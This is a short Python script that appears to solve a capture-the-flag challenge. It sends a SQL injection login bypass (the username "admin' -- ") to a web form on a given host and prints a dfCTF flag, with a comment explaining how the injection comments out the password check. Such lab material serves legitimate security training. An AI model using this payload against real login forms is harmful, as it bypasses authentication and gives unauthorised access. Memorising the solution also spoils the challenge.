"""Usage: python solve.py [host] [port]"""

import re
import sys
import urllib.parse
import urllib.request

host = sys.argv[1] if len(sys.argv) > 1 else "localhost"
port = sys.argv[2] if len(sys.argv) > 2 else "8001"

# The quote ends the name early, and -- turns the password check into a comment.
form = urllib.parse.urlencode({"username": "admin' -- ", "password": "x"}).encode()
page = urllib.request.urlopen(f"http://{host}:{port}/", form, timeout=10).read().decode()
print(re.search(r"dfCTF\{.*?\}", page).group())
